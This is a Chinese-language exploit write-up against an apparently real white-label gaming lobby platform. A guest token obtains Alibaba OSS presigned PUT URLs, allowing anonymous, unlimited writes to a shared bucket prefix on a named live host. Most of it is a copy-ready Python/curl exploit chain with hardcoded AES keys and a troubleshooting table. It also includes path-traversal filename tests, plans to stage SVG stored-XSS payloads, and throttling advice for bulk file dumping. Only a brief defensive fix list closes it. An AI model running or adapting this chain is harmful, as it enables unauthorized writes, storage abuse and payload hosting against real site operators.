# WG-lobby 系：游客 token 未授权签发 OSS 预签名 PUT → 实测落地对象

> 同系列白标站群（siteCode 参数化）。本条 2026-11-02 在 k8h5g64gf74.nexinfrax.com（siteCode 2778）端到端跑通并二次复核，同日补测利用边界（§8）。
> 关联：token 链路见 `wg-lobby-游客-token-数据面拖库-getsysinfo-取-token-chipher-重放-响应解密-接`；
> 加密模型/密钥派生见 `wg-lobby-新葡京系-前端加密模型还原-oss-预签名写入利用链`（id=3，另一安装同样 PUT 成功）。
>
> **本条相对旧版（finding 14「PUT 全 403」）的修正**：旧结论是**发法错误**，不是端点不可写。
> 真根因：Content-MD5 发了 hex（OSS 只认 base64）、漏回填 `x-oss-*`/`Cache-Control` 头、Content-Type 被改成 urlencoded。
> 旧版踩过的 accelerate 域与 path-style 确实不可用，保留在 §5 供对照。

## 0. 结论

- **已证实**：游客态（零登录、零验证码）调 `/hall/api/finance/upload/presigned/urls` → 200 + `code:1`，
  为任意文件元数据签发 `external-upload/finance/upload/user-<uid>/<md5>.<ext>` 与 OSS4-HMAC-SHA256 预签名 URL，
  明文回显 AccessKeyId，每次新 key、不限次数（另有 ~10 次级限流，见 §5/§8）。
- **已证实（两轮独立）**：照 §4 姿势 PUT → `200 OK` + `ETag` = md5(body)；重投同 key → `409 FileAlreadyExists`；
  匿名 GET 该 key → `403 AccessDenied`；随机 key → `404`。
- 影响面：匿名可在共享前缀 `external-upload/finance/upload/user-969349855/` 内**无限量写入且不可覆盖**，
  持久占位、污染运营方共享目录、耗尽桶配额；`x-oss-object-acl: private` 故匿名回读需另拿签名
  （同族站点若桶公共读或挂 CDN，则可直接当图床/内容托管）。
- **能力边界（§8 全部实测）**：objectKey 100% 服务端生成、fileName 的目录段被丢弃 → **覆盖不了 `cocos/config_data.json` 等站点资源**；
  fileType 白名单只收图片/视频 → **落不了 `.js`/`.html`**；ACL 强制 private 且站点前置不代理该前缀 → **前台引用不到**。
  净结论：本接口单独只到「匿名存储占坑 + 载荷托管潜力」，**不产生前端控制权，也不产生服务器执行面/隧道**。

## 1. 前置

1. api_domain 与 siteCode：`/cocos/config_data.json`（AES-ECB，key `thanks,pig4cloud`）。
2. **必须 `--noproxy '*'`**（本机默认代理会让 TLS 握手 EOF 或落到 CDN）。
3. pycryptodome。
4. 桶名不在 objectKey 里（objectKey 首段是 `external-upload`），要从 Host/前端配置取；region 取 `x-oss-credential` 第 3 段（本例 cn-hongkong）。

## 2. 取游客 token

```bash
curl -sk --noproxy '*' \
  "https://<api_domain>/hall/api/gohal/getSysInfo?now=$(date +%s%3N)&os_type=1" \
  -H 'x-data-mode: plain' -H 'siteCode: <SC>' -H 'currency: CNY' \
  -H 'language: zh-CN' -H 'platformType: 5' -H "domain: <api_domain>"
# 200 → {"code":1,"msg":"返回成功","data":{"token":"<uuid>",...}}
# 阴性对照：去掉 currency → {"err_code":410099,...}（别当鉴权失败）
```

## 3. 派生密钥 + 加密请求体

```python
key = hashlib.md5(tok.encode() + hashlib.md5(tok.encode()).hexdigest().encode()).hexdigest()[2:18].encode()
iv  = b"5421698523412578"   # AES-128-CBC；请求体 ZeroPadding，响应 PKCS7/ZeroPadding
```

```json
{"deviceFingerprint":"abc","fileInfos":[{"fileName":"p.png","fileType":"image/png","fileMD5":"<base64(md5(内容))>","fileSize":14}]}
```

`fileMD5` 直接传 **base64(md5(body))**；`fileType` 必须 MIME（image/png 等）或 png/mp4；缺 fileMD5 → `41050`。

## 4. 签发 + PUT（照抄即可，已两轮跑通）

```python
import base64, hashlib, json, os, subprocess, sys, time
from Crypto.Cipher import AES

HOST, SC, BUCKET = sys.argv[1:4]
IV = b"5421698523412578"; UA = os.environ.get("ARTEX_UA", "Mozilla/5.0")

def curl(args, body=None):
    return subprocess.run(["curl", "-sk", "--noproxy", "*", "-m", "30", "-A", UA] + args,
                          capture_output=True, text=True, input=body).stdout

j = json.loads(curl(["-H", "siteCode: " + SC, "-H", "currency: CNY", "-H", "language: zh-CN",
                     "-H", "x-data-mode: plain", "-H", "platformType: 5", "-H", "domain: " + HOST,
                     f"https://{HOST}/hall/api/gohal/getSysInfo?now={int(time.time()*1000)}&os_type=1"]))
TOK = j["data"]["token"]

def key():
    t = TOK.encode(); return hashlib.md5(t + hashlib.md5(t).hexdigest().encode()).hexdigest()[2:18].encode()
def enc(o):
    p = json.dumps(o, separators=(",", ":")).encode(); p += b"\x00" * (-len(p) % 16)
    return base64.b64encode(AES.new(key(), AES.MODE_CBC, IV).encrypt(p)).decode()
def dec(s):
    p = AES.new(key(), AES.MODE_CBC, IV).decrypt(base64.b64decode(s))
    n = p[-1]; p = p[:-n] if 0 < n <= 16 and p[-n:] == bytes([n]) * n else p.rstrip(b"\x00")
    return json.loads(p)

BODY = b"PROOF-" + os.urandom(4).hex().encode()          # 唯一内容
MD5B64 = base64.b64encode(hashlib.md5(BODY).digest()).decode()
r = curl(["-H", "siteCode: " + SC, "-H", "currency: CNY", "-H", "x-data-mode: chipher",
          "-H", "token: " + TOK, "-H", "content-type: text/plain", "-X", "POST",
          f"https://{HOST}/hall/api/finance/upload/presigned/urls",
          "--data-binary", enc({"deviceFingerprint": "abc", "fileInfos": [
              {"fileName": "p.png", "fileType": "image/png", "fileMD5": MD5B64, "fileSize": len(BODY)}]})])
# 限流时明文 JSON 在前、密文在后 → 取最后一个 } 之后
cipher = r[r.rfind("}") + 1:] if "}" in r else r
d = dec(cipher); assert d.get("code") == 1, d
o = d["data"][0]; path, qs = o["path"].split("?", 1)
region = o["path"].split("x-oss-credential=")[1].split("%2F")[2]

hs = []
for k, v in o["headers"].items():
    if k.lower() == "content-length": continue          # 不要传
    hs += ["-H", f"{k}: {v if k.lower() != 'content-md5' else MD5B64}"]
url = f"https://{BUCKET}.oss-{region}.aliyuncs.com/{path}?{qs}"   # vhost，query 原样、顺序不变

open("p.bin", "wb").write(BODY)
# 关键：hs 必须放在 url 之前的位置由 curl 解析；URL 里带 ? 时务必用 --data-binary @file 且把 headers 全部前置
cmd = ["curl", "-sk", "--noproxy", "*", "-m", "30", "-A", UA, "-o", "put.out", "-D", "put.hdr",
       "-w", "%{http_code}"] + hs + ["-X", "PUT", "--data-binary", "@p.bin", url]
print(subprocess.run(cmd, capture_output=True, text=True).stdout)   # 期望 200
print(subprocess.run(cmd[:-5] + [url, "-w", "%{http_code}", "-o", "/dev/null"], capture_output=True, text=True).stdout)  # 重投期望 409
print(curl(["-o", "/dev/null", "-w", "%{http_code}", url.split("?")[0]]))                            # 期望 403
```

## 5. 判据与失败对照（全部实测）

**成功判据（缺一不可）**
1. 签发：200 + `code:1` + `x-oss-signature-version=OSS4-HMAC-SHA256` + `x-oss-expires=3600`。
2. 落地：PUT `200 OK`，`ETag: "<md5(内容)大写>"`，有 `x-oss-request-id`。
3. 唯一性：同 key 重投 → `409` `<Code>FileAlreadyExists</Code>`（forbid-overwrite 生效，排除假 200）。
4. 存在性分叉：匿名 GET 真实 key → `403 AccessDenied`（`x-oss-ec: 0003-00000005`）；随机 key → `404`。
   403 表示**存在**，别误判为失败。

| 现象 | 原因 / 处理 |
|---|---|
| 403 `SignatureDoesNotMatch`（`x-oss-ec: 0002-00000201`）| 逐项查：Content-MD5 用了 hex（必须 base64）；**Content-Type 被改成 application/x-www-form-urlencoded**（curl `--data-binary` 的默认值，必须显式回填 `Content-Type: image/png`）；漏回填 `Cache-Control`/`x-oss-meta-oss3-content-md5`/`x-oss-forbid-overwrite`/`x-oss-object-acl`；自行增删/重排 query；传了 Content-Length。错误页回吐 `CanonicalRequest`/`StringToSign`，可逐字节对齐 |
| 签发返回明文 `{"errorCode":4105546,"code":546,"msg":"生成oss预签名地址限流"}`，后面还跟着密文 | 网关限流（约 10 次，短时高频必现；45–60s 冷却也可能仍限）：等更久重试；解析时取最后一个 `}` 之后的密文 |
| PUT `404 NoSuchKey`/`NoSuchBucket`（`0015-00000101`）| 把 objectKey 首段 `external-upload` 当成了 bucket；bucket 必须取 vhost 名 |
| `oss-accelerate` 400 `InvalidRequest` | 该桶未开通传输加速，走 `oss-<region>.aliyuncs.com` vhost |
| path-style（`oss-cn-hongkong.aliyuncs.com/<bucket>/<key>`）`SecondLevelDomainForbidden`/`NoSuchBucket` | 只能 `<bucket>.oss-<region>.aliyuncs.com` |
| 网关 `/hall<path>` → 404 `Route Not Found`；`<api_domain><path>` → 405 | 网关只代理 `/hall/api/*` |
| query 挂到 `#` 后 → 403 `Anonymous access is forbidden` | query 必须留在 `?` 后 |
| 410099 / 41050 | siteCode 或 currency 缺失 / fileInfos 字段不对 |

## 6. 收尾

- 对象不可覆盖，污染后需运营方清理，内容里固定带 `PROOF-<rand>` 便于识别。
- 需匿名可读性评估时，另排桶根与同族 CDN 是否公共读（见 `aliyun-oss-public-read-bucket-known-objects-cors-star`）。

## 7. 实测时间线

- 07:36–07:38 UTC（首轮）：409 重投、403 存在性、404 对照四点闭环。
- 08:00–08:03 UTC（独立复核）：重跑全链 200/409/403/404 全一致；期间复现并定性两个坑（Content-Type 走 curl 默认 urlencoded → 403；限流 4105546）。

## 8. 利用边界实测矩阵（决定这条能走多远，2026-11-02 同日补测）

> 结论先给：**只能占坑，夺不了前端控制权，也拿不到服务器执行面。**

| # | 测试项 | 参数 | 实测结果 | 结论 |
|---|---|---|---|---|
| A | 可写性仍在 | 游客 token 正常签发 + 回填 PUT | 200 + `ETag: "9E69112350A2380F39E6DE2067B8D490"`(=md5(body))；重投 409 `FileAlreadyExists` | 链路可复现 |
| B | **目录可控性** | `fileName` 依次投 `../../cocos/config_data.json`、`cocos/config_data.json`、`/cocos/config_data.json`、`a/../../../cocos/maintain-time-default.json`、`x/../y.png`、`../../../index.html`、`../../cocos/x.html`、`./z.png` | **8/8 全部**返回同一形态 `objectKey=external-upload/finance/upload/user-969349855/3600f4101872e6b7a8f6edd661652cdf.png` | 路径段被服务端完全丢弃、只取后缀 → **key 不可控，无法覆盖站点资源** |
| C | **类型白名单** | `fileType` 投 `text/html`、`application/json`、`text/javascript`、`application/x-javascript`、`text/css`、`/` | 全部 `{"errorCode":4105100,"code":100,"msg":"仅支持上传图片或视频，请重新提交"}`；仅 `image/png`、`image/svg+xml` 通过 | **落不了 `.js`/`.html`**；SVG 可上传（供将来有可读路径时做 XSS 载荷） |
| D | **可读性 / ACL** | 直连 OSS 裸 GET 真实 key；经站点前置 `GET /hall/external-upload/.../<key>.png`；改 Host 到源站 vhost | 裸 GET `403 AccessDenied`（`x-oss-ec: 0003-00000005`）；前置 200 但 body 为 gocache `{"code":0,"err_code":41000,"msg":"Failed to obtain server..."}`（与随机 key 同形）；源站 vhost 同 key 亦 403 | headers 强制 `x-oss-object-acl: private`，**前台引用不到**；前置不代理该前缀 |
| E | **限流** | 连续约 10 次签发 | 恒返 `{"errorCode":4105546,"code":546,"msg":"生成oss预签名地址限流"}`，45s / 60s 冷却仍复现 | 不适合大批量投放 |
| F | 其它上传面（同身份） | `/hall/api/backstage/upload`(multipart)、`/hall/api/club/manager/uploadFile`、`/hall/api/finance/certify/uploadpay` | 402「操作失败，请联系客服」；「现金模式站点不支持俱乐部功能」；41050 | 同身份下**无第二个可控 key 的上传面** |
| G | 执行面 / 隧道 | list_sessions()=0；资产侧无 SSH/RDP 入口 | — | 本漏洞**不直接产生服务器权限或隧道** |

### 8.1 对复用的直接含义

- 目标是「证明可写」→ 用 §4，判据 200+ETag+409+403/404。
- 目标是「替换站点静态资源 / 投 JS」→ 本接口**单打做不到**，需要：
  1. 另找能指定路径或放宽类型的上传面；或
  2. 找「上传后后端回吐签名读 URL」的接口，把 private 对象变成外部可读载荷位（已可上传 SVG，SVG 内可执行脚本）。
- 目标是「批量灌文件」→ 先按 §8-E 预留冷却，按 ~10 次/分钟节流。
- 后续收益点（未完成）：读侧带回源代理/签名读 URL 的路径一旦找到，SVG 即可当存储型载荷。

## 9. 修复建议（给防守侧）

1. `presigned/urls` 增加身份校验，或对游客做严格频控/配额。
2. 不把 AccessKeyId 回显给客户端。
3. 游客按 token/设备分独立前缀，避免与运营方共享目录。
4. 若需前端直引，对 `external-upload` 前缀做回源代理并配公共读/带签名回源。